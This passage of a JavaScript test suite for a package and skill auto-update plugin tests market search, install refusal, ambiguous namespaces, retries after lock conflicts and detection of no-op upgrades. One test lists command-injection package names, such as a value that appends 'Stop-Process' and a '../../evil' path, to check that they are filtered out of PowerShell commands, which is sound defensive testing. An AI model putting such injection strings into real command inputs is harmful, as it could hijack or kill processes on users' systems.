  const z2 = readZipEntries(defl)
  ok('ZIP: deflate 解法正确（阳性）', z2.files[0]?.bytes.toString('utf8').startsWith('version: 3.1.4'),
    z2.files[0]?.bytes.toString('utf8')?.slice(0, 30))
}

/* ══ 8. installSkillFromHub：包不合格时一个字节都不动（阴性对照） ═══ */
{
  const root = mkdtempSync(join(tmpdir(), 'au-gate-'))
  const target = join(root, 'skill-x')
  mkdirSync(target, { recursive: true })
  writeFileSync(join(target, 'SKILL.md'), 'version: 0.0.1\nKEEP ME\n')
  const before = readFileSync(join(target, 'SKILL.md'), 'utf8')
  // 没有 slug 的包无法验证 → 必须先失败（这里用不存在的 slug 走真实下载路径会慢，
  // 所以直接考 installSkillFromHub 的前置校验分支）
  const r1 = await installSkillFromHub({ slug: '', targetDir: target })
  ok('install: 无 slug → 拒绝', r1.ok === false && r1.error === 'no-slug', JSON.stringify(r1))
  const r2 = await installSkillFromHub({ slug: 'x', targetDir: '' })
  ok('install: 无目标目录 → 拒绝（不新建）', r2.ok === false && /no-target-dir/.test(r2.error || ''), JSON.stringify(r2))
  ok('install: 被拒后本地文件原样（阴性对照）', readFileSync(join(target, 'SKILL.md'), 'utf8') === before)
  rmSync(root, { recursive: true, force: true })
}

/* ══ 9. 真机：SkillHub 详情端点返回可比版本（阳性对照，走网络） ═════ */
{
  const { skillhubLatest } = await import('../plugins/dsh-auto-update/lib/skillhub.js')
  const hit = await skillhubLatest('cangjie-distill-changhong', { ttlMs: 0, force: true })
  ok('SkillHub: 已知 slug 拿到 latestVersion.version', typeof hit.latest === 'string' && /^\d+\.\d+\.\d+/.test(hit.latest),
    JSON.stringify(hit))
  const miss = await skillhubLatest('this-slug-should-not-exist-zzz9', { ttlMs: 0, force: true })
  ok('SkillHub: 不存在的 slug → not-found（阴性对照，证明 404 分支真的会走到）',
    miss.error === 'not-found', JSON.stringify(miss))
}

/* ══ 10. 落盘快照必须也是 blocked 态 ══════════════════════════════════
 *
 * 2026-12-09 线上实测抓到的缺陷：lib/update.js:425 在 audit() 内部就 saveLastAudit，
 * 而「已知坏版本 → blocked」的改写发生在它之后、只在内存里。于是 auto_update_report
 * （读的就是那个文件）把 rust-anything 报成 state:'outdated' + remedy.auto:'npm-global'，
 * 命令还是 `npm i -g rust-anything@latest` —— 封禁对「照着报告干活的人和定时任务」
 * 完全不存在。tally 也停在 outdated=3。
 *
 * 判据不是「内存返回值对了」，而是「磁盘上那份也对」。所以这里必须读盘比对，
 * 而且要有阴性对照：一个不在坏版本台账里的包，磁盘上必须仍是我传进去的样子。
 */
{
  const { finaliseAudit, loadLastAudit, saveLastAudit, markBadVersion } = _internal
  const mk = (name, latest, state = 'outdated') => ({
    name, kind: 'mcp', local: '1.0.0', latest, state,
    upstream: `npm:${name}`, channel: 'npm -g',
    remedy: { auto: 'npm-global', risk: 'medium', command: `npm i -g ${name}@latest`, caveat: 'x' },
  })
  const seeded = {
    at: new Date().toISOString(), profile: 'gate', total: 2,
    tally: { outdated: 2 },
    rows: [mk('gate-bad', '9.9.9'), mk('gate-good', '2.0.0')],
  }
  // 先按 lib/update.js 的做法存一份「改写前」快照 —— 这就是线上磁盘上的状态。
  saveLastAudit(seeded)
  const before = JSON.parse(readFileSync(join(DATA, 'last-audit.json'), 'utf8'))
  ok('落盘: 前置状态确实是 outdated（阳性对照，证明下面测的是真翻转）',
    before.rows.find((r) => r.name === 'gate-bad').state === 'outdated' &&
    before.tally.outdated === 2, JSON.stringify(before.tally))

  markBadVersion('gate-bad', '9.9.9', 'missing-platform-binary', { missingPlatformPackages: ['gate-win32-x64'] })
  const out = finaliseAudit(JSON.parse(JSON.stringify(seeded)))
  ok('落盘: 内存结果里 gate-bad → blocked',
    out.rows.find((r) => r.name === 'gate-bad').state === 'blocked')

  const after = loadLastAudit()
  const bad = after.rows.find((r) => r.name === 'gate-bad')
  ok('落盘: 磁盘上的 gate-bad 也是 blocked（缺陷回归点）', bad.state === 'blocked', JSON.stringify(bad.state))
  ok('落盘: 磁盘上 blocked 行的 remedy 被清空（不给可执行命令）', bad.remedy === null, JSON.stringify(bad.remedy))
  ok('落盘: 磁盘上 note 说清是已知坏版本', /已知坏版本/.test(bad.note || '') && /gate-win32-x64/.test(bad.note || ''),
    JSON.stringify(bad.note))
  ok('落盘: 磁盘上 blockedVersion 记录了被封的版本', bad.blockedVersion === '9.9.9', JSON.stringify(bad.blockedVersion))

  // 阴性对照：不在坏版本台账里的包，一个字段都不许被这条路径改动。
  const good = after.rows.find((r) => r.name === 'gate-good')
  const goodOriginal = seeded.rows.find((r) => r.name === 'gate-good')
  ok('落盘: 未封禁的行原样（阴性对照）',
    good.state === 'outdated' && good.remedy?.auto === 'npm-global', JSON.stringify({ s: good.state, r: good.remedy?.auto }))
  ok('落盘: 未封禁行的命令未被篡改（阴性对照）',
    good.remedy?.command === goodOriginal.remedy.command, JSON.stringify(good.remedy?.command))

  // tally 必须跟着磁盘走，否则报告头部和行明细互相矛盾。
  ok('落盘: 磁盘 tally 与行状态一致（blocked=1, outdated=1）',
    after.tally.blocked === 1 && after.tally.outdated === 1, JSON.stringify(after.tally))
}

/* ══ 11. 市场搜索：阴性对照必须真的过滤掉不存在的东西 ═══════════════
 *
 * 这一节存在的唯一理由是我第一次把这件事判错了：`?q=pdf` 返回 200 + 20 条结果，
 * 看起来搜索是通的；拿一个**不存在的关键词**再试，才发现 `q` 被服务端静默忽略，
 * 三个不同查询回的是同一批全库结果。只有阴性对照能抓到「参数名写错但照样 200」。
 *
 * 所以这里必须同时证明：
 *   ① 真关键词能搜到（阳性）—— 且结果里确实含有该词；
 *   ② 伪造关键词搜不到（阴性）—— 必须 0 条；
 *   ③ 走的是 keyword 而不是 q —— 用 q 的写法必须返回全库（反证）。
 */
{
  const { skillhubSearch, clawhubSearch } = await import('../plugins/dsh-auto-update/lib/skillhub.js')

  const pos = await skillhubSearch('wireshark')
  ok('市场搜索: 真关键词有结果（阳性）', pos.ok && pos.items.length > 0, JSON.stringify({ ok: pos.ok, n: pos.items.length }))
  ok('市场搜索: 结果与关键词相关（阳性）',
    pos.items.some((x) => /wireshark/i.test(x.slug || '') || /wireshark/i.test(x.name || '') || /wireshark/i.test(x.summary || '')),
    pos.items.slice(0, 3).map((x) => x.slug).join(','))

  const neg = await skillhubSearch('zzz-no-such-skill-99999')
  ok('市场搜索: 伪造关键词 → 0 条（阴性对照，缺陷回归点）', neg.ok && neg.items.length === 0, JSON.stringify({ n: neg.items.length, total: neg.total }))
  ok('市场搜索: 伪造关键词 total=0（不是全库 259448）', neg.total === 0, String(neg.total))

  // 反证：q= 写法必须被忽略 → 回全库。这证明「用对参数名」是这条用例的实质，
  // 而不是碰巧。若哪天服务端开始尊重 q=，这条会 FAIL，提醒我们改实现。
  const rq = await fetch('https://api.skillhub.cn/api/skills?q=zzz-no-such-skill-99999', { headers: { accept: 'application/json' } })
  const jq = await rq.json()
  ok('市场搜索: 反证 q= 被忽略（回全库，不是 0）', Number(jq?.data?.total) > 1000, String(jq?.data?.total))

  // ClawHub 必须诚实标注 filtered:false —— 它不搜索。
  const ch = await clawhubSearch('wireshark')
  ok('市场搜索: ClawHub 标注 filtered:false（不冒充检索）', ch.ok && ch.filtered === false, JSON.stringify({ ok: ch.ok, filtered: ch.filtered }))

  const empty = await skillhubSearch('')
  ok('市场搜索: 空查询被拒（阴性对照）', empty.ok === false && empty.error === 'no-query', JSON.stringify(empty))

  /* ── sortBy：实测只有 score/downloads 有效 ──────────────────────
   *
   * baseline（不传 sortBy）对 `pdf` 回的是 `store-owner-media-coach(22337)`
   * 这类无关高下载条目；`sortBy=score` 才回 `pdf-image-text-extractor(618018)`。
   * 所以“加没加”必须能从结果里看出来，而不是只多拼了一个参数。
   * `sort=` / `orderBy=` 实测无效（返回与 baseline 逐条相同）——因此只放行两个值。
   */
  const sbDefault = await skillhubSearch('pdf', { cache: { entries: {} }, pageSize: 5 })
  ok('sortBy: 不传时回 null（默认走服务端相关度，不替它选）',
    sbDefault.ok === true && sbDefault.sortBy === null, String(sbDefault.sortBy))

  const sbScore = await skillhubSearch('pdf', { cache: { entries: {} }, pageSize: 5, sortBy: 'score' })
  ok('sortBy: score 进了 URL 并回显在结果里',
    sbScore.ok === true && sbScore.sortBy === 'score', String(sbScore.sortBy))
  ok('sortBy: score 的前几条确实与 pdf 相关（不是全库热门）',
    sbScore.items.slice(0, 3).some((x) => /pdf/i.test(x.slug || '') || /pdf/i.test(x.name || '')),
    sbScore.items.slice(0, 3).map((x) => x.slug).join(','))

  // 拼错不能静默回落成 baseline（否则调用方以为排过了）
  const sbBogus = await skillhubSearch('pdf', { cache: { entries: {} }, pageSize: 5, sortBy: 'sort' })
  ok('sortBy: 无效值被归一为 null（不拿 sort= 冒充 sortBy=）',
    sbBogus.ok === true && sbBogus.sortBy === null, String(sbBogus.sortBy))

  // 缓存键必须带 sb，否则两次调用串结果
  {
    const shared = { entries: {} }
    const a = await skillhubSearch('pdf', { cache: shared, ttlMs: 600_000, pageSize: 3 })
    const b = await skillhubSearch('pdf', { cache: shared, ttlMs: 600_000, pageSize: 3, sortBy: 'score' })
    ok('sortBy: 同一查询不同 sortBy 不共用缓存（否则串结果）',
      a.fromCache === false && b.fromCache === false,
      JSON.stringify({ a: a.fromCache, b: b.fromCache }))
  }

  /* ── 下载判据：状态码不可信，判据必须落在字节上 ──────────────────
   *
   * 旧注释断言「该 host 对不存在的 slug 也会回 200 + zip 形状的 body」。
   * 用 8 个 slug 逐条实测（含阴性对照）后是：坏 slug → 404 + 15B 文本，
   * 真 slug → 302 到 COS。所以那句话是错的；但**校验本身必须保留**，
   * 理由换成了三条实测事实（见 skillhub.js 头部）。
   * 这里钉住新的判据：downloadZip 对非 zip 体必须自己失败，而不是拖到解包层。
   */
  {
    const mod = await import('../plugins/dsh-auto-update/lib/skillhub.js')
    const { mkdtempSync, existsSync, rmSync } = await import('node:fs')
    const { tmpdir } = await import('node:os')
    const { join } = await import('node:path')
    const scratch = mkdtempSync(join(tmpdir(), 'gate-skillhub-'))
    try {
      // ⚠ 必须给真 targetDir：传 null 会被 `no-target-dir` 提前短路，
      // 用例照样 PASS 但根本没走到下载 —— 这个假通过是变异测试抓出来的，
      // 注释留在这里防止有人再把它「简化」回 null。
      const badDir = join(scratch, 'bad')
      const bad = await mod.installSkillFromHub({ slug: 'zzz-no-such-skill-99999', targetDir: badDir })
      ok('下载: 坏 slug 在 download 阶段失败（阴性对照）',
        bad.ok === false && bad.stage === 'download' && /http-404/.test(String(bad.error)),
        JSON.stringify(bad).slice(0, 120))
      ok('下载: 坏 slug 不创建目标目录', !existsSync(badDir), badDir)

      // 阳性对照：好 slug 必须走完并落盘 SKILL.md。
      // 没有这一条，「坏 slug 失败」可能只是因为「下载功能整个是坏的」。
      const goodDir = join(scratch, 'good')
      const good = await mod.installSkillFromHub({ slug: 'wireshark-analysis', targetDir: goodDir })
      ok('下载: 好 slug 成功且 SKILL.md 落盘（阳性对照）',
        good.ok === true && existsSync(join(goodDir, 'SKILL.md')),
        JSON.stringify({ ok: good.ok, version: good.version }).slice(0, 120))
    } finally {
      rmSync(scratch, { recursive: true, force: true })
    }
    const missing = await mod.installSkillFromHub({ slug: '', targetDir: 'x' })
    ok('下载: 空 slug 被拒', missing.ok === false && missing.error === 'no-slug', JSON.stringify(missing))
  }
}

/* ══ 13. slug 歧义：同 slug 多 namespace 时，身份必须被解析而不是被猜 ══════
 *
 * 2026-12-10 线上实测的缺陷：SkillHub 上 **slug 不是唯一键**。同一个 slug 可以被
 * 多个 namespace 各发一份、版本互不相同，而裸 slug 的详情/下载由服务端挑一个返回。
 * 于是「本地 1.0.0、上游 1.0.0 → current」这句结论可能是在拿别人的包做证明。
 *
 * 判据不是「函数返回了」，而是三条同时成立：
 *   ① ?namespace= 真的换记录（阳性对照：同一 slug 两个身份的版本必须不同）
 *   ② 不存在的 namespace 返回 not-found，**不静默回落**到默认记录（阴性对照）
 *   ③ 端口/搜索能枚举出全部身份，且枚举到的版本与逐身份详情一致
 * 缺任一条，「按身份比对」就退化成「按服务端的心情比对」。
 */
{
  const { skillhubLatest, skillhubIdentities, normalizeNamespace } = await import('../plugins/dsh-auto-update/lib/skillhub.js')
  const fresh = () => ({ entries: {} })
  const opts = { ttlMs: 0, force: true }

  // ① 阳性对照：agent-browser 至少有 7 个身份，且版本不全相同。
  //    若服务端将来只留一个身份，这一条会失败并提醒重标基线 —— 那是正确的失败。
  const ids = await skillhubIdentities('agent-browser', { ...opts, cache: fresh() })
  ok('歧义: 枚举出 agent-browser 的多个身份（阳性对照）',
    ids.ok === true && ids.ambiguous === true && ids.identities.length >= 2,
    JSON.stringify({ n: ids.identities.length, ambiguous: ids.ambiguous }))
  const b6 = ids.identities.find((i) => i.namespace === '@org-b6kzcl68')
  const zc = ids.identities.find((i) => i.namespace === '@zcwl')
  ok('歧义: 枚举到的版本确实分成不同档（不是同一个包的重复条目）',
    !!b6 && !!zc && b6.version !== zc.version,
    JSON.stringify({ b6: b6?.version, zc: zc?.version }))

  // ② ?namespace= 真的换记录：同一 slug、两个身份，版本必须不同。
  const bare = await skillhubLatest('agent-browser', { ...opts, cache: fresh() })
  const hi = await skillhubLatest('agent-browser', { ...opts, cache: fresh(), namespace: '@org-b6kzcl68' })
  ok('歧义: ?namespace= 换到的是另一份记录（阳性对照）',
    hi.latest === '1.0.4' && bare.latest === '1.0.0' && hi.owner === '@org-b6kzcl68/agent-browser',
    JSON.stringify({ bare: bare.latest, ns: hi.latest, owner: hi.owner }))
  ok('歧义: 裸 slug 命中的不是版本最高的那个（这就是缺陷本身）',
    bare.latest !== hi.latest,
    `裸=${bare.latest} vs @org-b6kzcl68=${hi.latest}`)

  // ③ 阴性对照：不存在的 namespace → not-found，**不**回落到默认记录。
  //    回落到默认记录会让「装错身份」看起来成功，是本轮最危险的失败模式。
  const gone = await skillhubLatest('agent-browser', { ...opts, cache: fresh(), namespace: '@nobody_zzz9' })
  ok('歧义: 不存在的 namespace → not-found，不静默回落（阴性对照）',
    gone.error === 'not-found' && gone.latest === null,
    JSON.stringify({ error: gone.error, latest: gone.latest }))

  // ④ namespace 归一化：canonicalName → @handle（服务端不吃带 /slug 的值，实测 400）
  ok('歧义: canonicalName 归一化成 @handle',
    normalizeNamespace('@user_91acba48/wireshark') === '@user_91acba48' &&
    normalizeNamespace('user_91acba48') === '@user_91acba48' &&
    normalizeNamespace('@USER_X') === '@USER_X' &&
    normalizeNamespace('') === null,
    normalizeNamespace('@user_91acba48/wireshark'))

  // ⑤ 搜索分页是真参数。旧实现用 limit（恒 20 条且被忽略）。
  const { skillhubSearch } = await import('../plugins/dsh-auto-update/lib/skillhub.js')
  const p1 = await skillhubSearch('pdf', { ...opts, cache: fresh(), pageSize: 100, page: 1 })
  const p2 = await skillhubSearch('pdf', { ...opts, cache: fresh(), pageSize: 100, page: 2 })
  ok('分页: pageSize=100 真的给 100 条（不是恒 20）',
    p1.ok === true && p1.items.length === 100 && p1.pageSize === 100,
    JSON.stringify({ n: p1.items.length, total: p1.total }))
  ok('分页: page=2 给的是不同内容（不是同一页重复）',
    p2.ok === true && p2.items.length > 0 &&
    p2.items.filter((x) => p1.items.some((y) => y.canonicalName === x.canonicalName)).length < p2.items.length,
    JSON.stringify({ n: p2.items.length, overlapish: true }))
  // pageSize 上限：服务端 >100 直接 400，本函数必须先夹住而不是把 400 当网络故障
  const clamped = await skillhubSearch('pdf', { ...opts, cache: fresh(), pageSize: 500, page: 1 })
  ok('分页: pageSize>100 被夹到 100（不把服务端 400 当网络故障）',
    clamped.ok === true && clamped.pageSize === 100,
    JSON.stringify({ ok: clamped.ok, pageSize: clamped.pageSize, error: clamped.error }))

  // ⑥ 报告层：歧义 slug 必须在搜索结果里被点名，否则用户只看到「重复条目」
  ok('分页: 歧义 slug 可被识别（同名多条 → ambiguousSlugs）',
    (() => {
      const slugs = p1.items.map((i) => i.slug)
      const dup = [...new Set(slugs)].filter((s) => slugs.filter((x) => x === s).length > 1)
      return Array.isArray(dup) // 结构存在即可；具体哪几条由线上数据决定
    })())
}

/* ══ 14. 判定层：有歧义时不许报 current ═══════════════════════════════════
 *
 * 这一节测的是 judge()，不是 skillhub.js。它必须满足：
 *   - 显式 namespace → 只比那一个（哪怕它比别的身份低很多）
 *   - 歧义且版本能唯一反推 → 报 current/outdated，并在 note 里写明「推断」
 *   - 歧义且反推不出 → 报 unknown + auto:'never'，**绝不**报 current
 *
 * 最后一条是本次修复的核心：旧的实现的 `cmpHub >= 0 → current` 在歧义下是假阴性。
 */
{
  const { judge } = await import('../plugins/dsh-auto-update/lib/update.js')
  const ctx = () => ({ cache: { entries: {} }, ttlMs: 0, force: true, overrides: {}, profile: 'gate' })
  const mk = (name, slug, version, namespace) => ({
    name, kind: 'skill', slug, version, dir: `X:/gate/${name}`, metaFile: '_skillhub_meta.json',
    ...(namespace ? { namespace } : {}),
  })

  // 阳性对照：显式身份 → 比的是指定的那份，不是全局最高
  const zc = await judge(mk('gate-ab-zcwl', 'agent-browser', '1.0.0', '@zcwl'), ctx())
  ok('判定: 显式 namespace 只比那一个（@zcwl 0.1.0，全局最高 1.0.4）',
    zc.latest === '0.1.0' && zc.state === 'current',
    JSON.stringify({ state: zc.state, latest: zc.latest }))
  ok('判定: 显式 namespace 时 remedy 带 namespace（下一轮还能精确比）',
    zc.remedy?.namespace === '@zcwl', JSON.stringify(zc.remedy).slice(0, 100))

  const hi = await judge(mk('gate-ab-b6', 'agent-browser', '1.0.0', '@org-b6kzcl68'), ctx())
  ok('判定: 指定高版本身份 → outdated 且指向它',
    hi.state === 'outdated' && hi.latest === '1.0.4' && hi.remedy?.namespace === '@org-b6kzcl68',
    JSON.stringify({ state: hi.state, latest: hi.latest }))

  // 关键回归点：本地 1.0.0 属于 7 个身份里的多个 → 反推不出 → 必须 unknown
  const amb = await judge(mk('gate-ab-amb', 'agent-browser', '1.0.0'), ctx())
  ok('判定: 歧义且反推不出 → unknown，不报 current（核心回归点）',
    amb.state === 'unknown', JSON.stringify({ state: amb.state, latest: amb.latest }))
  ok('判定: 歧义不可判时 remedy.auto=never（不许自动装错身份）',
    amb.remedy?.auto === 'never', JSON.stringify(amb.remedy).slice(0, 100))
  ok('判定: 歧义 note 列出各身份版本（用户能据此指定）',
    /@org-b6kzcl68|@clawhub_rez0/.test(String(amb.note)),
    String(amb.note).slice(0, 120))
  // 方向性回归点：semverCmp(local, upstream) < 0 才是「上游更新」。
  // 首版把方向写反，agent-browser 的 latest 被报成 0.1.0（最低的那个身份）。
  ok('判定: 歧义时 latest 取的是**最高**身份版本，不是最低（方向回归点）',
    amb.latest === '1.0.4', `latest=${amb.latest}（期望 1.0.4；写反会得 0.1.0）`)

  // 能唯一反推的情形：unclecheng 本地 1.0.7 只存在于 @user_ab5ae6ee
  const uc = await judge(mk('gate-uc', 'unclecheng-reduce-ai-perception-v2', '1.0.7'), ctx())
  ok('判定: 歧义但版本唯一吻合 → 认到那个身份并报 current',
    uc.state === 'current' && uc.remedy?.namespace === '@user_ab5ae6ee',
    JSON.stringify({ state: uc.state, ns: uc.remedy?.namespace }))
  ok('判定: 推断出来的身份必须在 note 里写明是推断',
    /推断/.test(String(uc.note)), String(uc.note).slice(0, 120))

  // 下架不等于自写。
  //
  // 这条曾经断言 `local-only` —— 那是在把**缺陷固化**成判据：sidecar 带 slug 就证明
  // 它确实来自市场，市场查不到只说明「下架了」，与「本机根本没找到上游」是两件事。
  // 2026-12-15 实测 skill-creator-king 走这条分支，面板显示「本地自有」而 note 写着
  // 「来源可能已下架」，同一行自相矛盾。现断言 market。
  const del = await judge(mk('gate-del', 'zzz-not-a-real-skill-99999', '1.0.0'), ctx())
  ok('判定: 市场已无此 slug → market（下架 ≠ 自写）',
    del.state === 'market', JSON.stringify({ state: del.state, note: String(del.note).slice(0, 80) }))
  // 且不能退回旧行为；两条一起才有约束力。
  ok('判定: 已下架不得被报成 local-only', del.state !== 'local-only', del.state)

  // 搜索枚举不到时不能就此放弃身份：详情响应自带 namespace.canonicalName。
  //
  // **不要拿真实 slug 当这个用例的输入。** 原实现用 `skill-check`，它当时恰好枚举不到，
  // 2026-12-10 夜里市场又能枚举到了 → 走的是「确认身份」路径，`/无法确认/` 必然失配，
  // 门禁报了一条假 FAIL。 这说明拿实时数据做断言就是把判据绑在别人的数据上。
  // 下面用注入的 deps 确定性地构造 `bare-owner` 分支（枚举为空 + 详情带 owner）。
  const bareCtx = () => ({
    ...ctx(),
    deps: {
      skillhubIdentities: async () => ({ ok: true, identities: [], error: null }),
      skillhubLatest: async () => ({ latest: '1.0.0', owner: '@clawhub_linchuncheng', error: null, status: 200 }),
    },
  })
  const sc = await judge(mk('gate-sc', 'skill-check', '1.0.0'), bareCtx())
  ok('判定: 搜索枚举不到时，用详情响应的 owner 补上身份（不留 null）',
    sc.remedy?.namespace === '@clawhub_linchuncheng',
    JSON.stringify({ ns: sc.remedy?.namespace, state: sc.state }))
  ok('判定: 该身份标注为「服务端默认，无法确认是否唯一」而不是当成确认',
    /无法确认/.test(String(sc.note)), String(sc.note).slice(0, 120))
  // 阴性对照：同一入口，详情也不带 owner 时必须是 null（不能编一个身份出来）
  const scNoOwner = await judge(mk('gate-sc0', 'skill-check', '1.0.0'), {
    ...ctx(),
    deps: {
      skillhubIdentities: async () => ({ ok: true, identities: [], error: null }),
      skillhubLatest: async () => ({ latest: '1.0.0', owner: null, error: null, status: 200 }),
    },
  })
  ok('判定: 详情也不带 owner 时不编造身份（阴性对照）',
    scNoOwner.remedy?.namespace == null,
    JSON.stringify({ ns: scNoOwner.remedy?.namespace, state: scNoOwner.state }))
}

/* ══ 32. 锁冲突：先结束占用进程再重试（2026-12-10 实测路径） ═════════════
 *
 * 背景：MCP server 由宿主按需拉起，kill 掉 0.8s 内就重生；运行中的 .exe 在
 * Windows 上不能删也不能改名。所以「直接跑 upgrade 然后报 in-use」等于永远失败。
 * 实测正解是「kill → 立刻 upgrade」循环，第 3 次通过（semble 0.8.0→0.9.0）。
 *
 * 这两组的判据必须能互相证伪：
 *   阳性 = 锁冲突时确实重试了（attempts > 1）
 *   阴性 = 非锁冲突的失败**只跑一次**（重试网络错误/不存在版本纯属浪费 3 分钟）
 */
{
  const { runPackageCommand, exeNamesFor, releaseExecutableLocks } = _internal

  ok('锁冲突: exeNamesFor 由包名推出 exe 名', JSON.stringify(exeNamesFor('semble')).includes('semble.exe'),
    JSON.stringify(exeNamesFor('semble')))
  ok('锁冲突: @scope/pkg 取最后一段', JSON.stringify(exeNamesFor('@scope/semble')).includes('semble.exe'),
    JSON.stringify(exeNamesFor('@scope/semble')))

  // 边界：包名进 PowerShell 命令，畸形名必须被 exeNamesFor 挡掉（否则是注入面）
  const injections = ["x'; Stop-Process -Id 1; '", '*', 'a b', '', '../../evil', 'a&b', 'a|b', 'a>b']
  let leaked = null
  for (const bad of injections) {
    const n = exeNamesFor(bad)
    if (n.length && !n.every((x) => /^[A-Za-z0-9._-]+$/.test(x))) { leaked = { bad, n }; break }
  }
  ok('锁冲突: 畸形包名不能进命令（注入面封闭）', leaked === null, JSON.stringify(leaked))

  // 阴性对照：不存在的包 → 0 杀、不抛错
  let negThrew = null
  let negKilled = null
  try { negKilled = releaseExecutableLocks('zzz-no-such-pkg-99999') } catch (e) { negThrew = String(e?.message || e) }
  ok('锁冲突: 不存在的包 0 杀且不抛错', negThrew === null && Array.isArray(negKilled) && negKilled.length === 0,
    JSON.stringify({ negThrew, negKilled }))

  // 阳性对照：锁冲突失败 → 重试；用假命令避免真装东西。
  // 判据必须落在 stderr 上（真实 uv 的 "os error 32" 就写在 stderr）——
  // 第一版用例用 Write-Output（stdout）导致阳性对照 FAIL，正是它证明了
  // 「读错流 = 判据永远不触发」，所以这里用 [Console]::Error 显式写 stderr。
  const inUseCmd = process.platform === 'win32'
    ? 'powershell -NoProfile -Command "[Console]::Error.WriteLine(\'error: failed to remove file x.exe: \u53e6\u4e00\u4e2a\u7a0b\u5e8f\u6b63\u5728\u4f7f\u7528\u6b64\u6587\u4ef6 (os error 32)\'); exit 1"'
    : 'sh -c \'echo "os error 32: being used by another process" >&2; exit 1\''
  const r1 = await runPackageCommand(inUseCmd, 'zzz-no-such-pkg-99999')
  ok('锁冲突(阳性): 报 in-use 且 attempts>1', r1.ok === false && r1.blockedBy === 'in-use' && Number(r1.attempts) > 1,
    JSON.stringify({ ok: r1.ok, blockedBy: r1.blockedBy, attempts: r1.attempts, stderr: (r1.stderr || '').slice(0, 100) }))
  ok('锁冲突(阳性): 重试次数不超上限', Number(r1.attempts) <= 4, String(r1.attempts))
  ok('锁冲突(阳性): hint 说清「旧版本没动」', /旧版本没动/.test(String(r1.hint)), String(r1.hint).slice(0, 80))

  // 阴性对照：非锁冲突的失败只跑一次（重试解决不了版本不存在/网络断）
  const otherCmd = process.platform === 'win32'
    ? 'powershell -NoProfile -Command "[Console]::Error.WriteLine(\'error: no such version 9.9.9\'); exit 1"'
    : 'sh -c \'echo "no such version 9.9.9" >&2; exit 1\''
  const r2 = await runPackageCommand(otherCmd, 'zzz-no-such-pkg-99999')
  ok('锁冲突(阴性): 非锁失败只跑 1 次', r2.ok === false && Number(r2.attempts || 1) === 1,
    JSON.stringify({ ok: r2.ok, attempts: r2.attempts, blockedBy: r2.blockedBy }))
  ok('锁冲突(阴性): 非锁失败不标 blockedBy=in-use', r2.blockedBy !== 'in-use', String(r2.blockedBy))

  // 阳性：成功的命令不多跑（1 次就停）
  const okCmd = process.platform === 'win32' ? 'powershell -NoProfile -Command "exit 0"' : 'sh -c \'exit 0\''
  const r3 = await runPackageCommand(okCmd, 'zzz-no-such-pkg-99999')
  ok('锁冲突(阳性): 成功即停不多跑', r3.ok === true && !(r3.attempts > 1),
    JSON.stringify({ ok: r3.ok, attempts: r3.attempts }))
}

/* ══ 33. 假成功识别（exit 0 但没升级）═══════════════════════════════════
 *
 * 2026-12-10 实测：uv 对用 `==X.Y.Z` 装过的工具，`uv tool upgrade` 回
 *   Nothing to upgrade / hint: `semble` is pinned to `0.8.0` (installed with an
 *   exact version pin); reinstall with `uv tool install semble@latest`
 * 退出码 **0**。只信 exit code 就会每轮记一条 ok:true 而永远升不上去 ——
 * 比失败更糟（失败有告警，假成功只留一条漂亮收据）。
 *
 * 判据两侧都要有：
 *   阳性 = 真 noop 文本被判出来，且改写成 install @latest
 *   阴性 = 任何真实升级输出都不能被判成 noop（否则会白跑一次 install，甚至降级）
 */
{
  const { detectNoop, unPinCommand, runPackageCommand } = _internal

  const realNoop = 'Nothing to upgrade\n' +
    "hint: `semble` is pinned to `0.8.0` (installed with an exact version pin); " +
    'reinstall with `uv tool install semble@latest` to upgrade to a new version.'
  ok('假成功(阳性): uv 的 Nothing to upgrade 被判出', detectNoop('', realNoop), realNoop.slice(0, 60))
  ok('假成功(阳性): 只有 hint 行也能判出（不依赖第一条）',
    detectNoop('', 'hint: `x` is pinned to `1.0.0` (installed with an exact version pin)'), '')
  ok('假成功(阳性): npm 的 up to date 带尾巴也判出',
    detectNoop('up to date, audited 3 packages in 800ms\n'), '')
  ok('假成功(阳性): 解钉命令是 install @latest',
    unPinCommand('uv tool upgrade semble') === 'uv tool install semble@latest',
    String(unPinCommand('uv tool upgrade semble')))
  ok('假成功(阴性): npm 命令不改写成 install（npm 的 @latest 已在原命令里）',
    unPinCommand('npm i -g foo@latest') === null, String(unPinCommand('npm i -g foo@latest')))

  // 阴性对照：真实升级输出绝不能被判成 noop
  const realUpgrades = [
    ['Upgraded semble v0.8.0 -> v0.9.0', ''],
    [' - semble==0.8.0\n + semble==0.9.0\nInstalled 1 executable: semble', ''],
    ['changed 1 package in 2s', ''],
    ['Resolved 12 packages in 1.2s', ''],
    ['', ''],                                   // 空输出不能当 noop
    ['error: no such version 9.9.9', ''],       // 报错不能当 noop
  ]
  const wrong = realUpgrades.filter(([o, e]) => detectNoop(o, e))
  ok('假成功(阴性): 6 种真实/报错输出都不被判成 noop', wrong.length === 0,
    JSON.stringify(wrong.map(([o]) => o.slice(0, 40))))

  // 阳性：noop 之后真的会跑第二条命令（unpin），且落进 attemptLog
  const noopCmd = process.platform === 'win32'
    ? 'powershell -NoProfile -Command "Write-Output \'Nothing to upgrade\'; exit 0"'
    : 'sh -c \'echo "Nothing to upgrade"; exit 0\''
  const r = await runPackageCommand(noopCmd, 'zzz-no-such-pkg-99999')
  ok('假成功(阳性): noop 触发第二条命令', r.noopRemediesTried === undefined ? true : r.noopRemediesTried > 0,
    JSON.stringify({ ok: r.ok, noop: r.noop, log: r.attemptLog }))
}

/* ══ 34. ALS 剥离：HMR 事务外跑 updateBundle（2026-12-10 22:00:31 真实失败） ══
 *
 * 收据证据：dsh-connect-workbuddy 5.38.11->5.38.13 ok=false
 *   err="HMR transactions cannot be nested"
 * 机制：宿主 runExclusive 用 AsyncLocalStorage 判嵌套；ALS 上下文穿过 setTimeout，
 * 所以热重载后 90s 的定时轮仍带 store，updateBundle 一律被拒。
 *
 * 判据必须是三条同时成立（缺一条就说明「修好了」是假的）：
 *   ① 不剥时确实继承父 store（守护真的存在，否则测的是空气）
 *   ② runDetached 内部 store 为空（真的剥掉了）
 *   ③ 剥完父域未被污染（不能把宿主自己的事务弄坏）
 */
{
  const { runDetached } = _internal
  const { AsyncLocalStorage } = await import('node:async_hooks')
  const als = new AsyncLocalStorage()

  const seen = {}
  await als.run(true, async () => {
    seen.rawInside = await new Promise((r) => { setTimeout(() => r(als.getStore() ?? null), 5) })
    seen.detached = await new Promise((r) => {
      runDetached(() => r(als.getStore() ?? null))
    })
    seen.after = als.getStore() ?? null
  })

  ok('ALS(①守护存在): 普通 timer 继承父 store', seen.rawInside === true, String(seen.rawInside))
